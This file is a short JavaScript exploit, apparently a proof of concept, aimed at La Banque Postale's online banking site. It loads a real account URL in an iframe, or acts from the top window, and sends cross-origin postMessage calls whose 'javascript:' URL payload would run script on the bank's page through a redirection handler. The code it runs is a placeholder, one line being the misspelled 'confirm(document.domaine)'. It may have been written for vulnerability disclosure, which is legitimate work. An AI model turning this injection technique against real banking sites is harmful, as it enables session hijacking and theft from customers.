(function () {
    var secret = 'confirm(document.domaine)'
    var payload = 'atob(base64)';
    var URL = 'https://voscomptesenligne.labanquepostale.fr/voscomptes/canalXHTML/sso/q79/init-q79.ea?type=sinistre&identifiantContrat=c12496c7764ee5422dca';
    if (window.top.location.origin === 'https://voscomptesenligne.labanquepostale.fr') {
        var obj = {
            type: 'redirection',
            message: {
                url: `javascript:${payload}`
            }
        };
        window.top.postMessage(obj, '*');
    } else {
        var compte = document.createElement('iframe');
        document.body.appendChild(compte);
        compte.src = URL
        compte.onload = () => {
            compte.contentWindow.postMessage(`ecarteBleuAEM::javascript:${payload};`, '*')
        }; //retry si fail
    }
})();
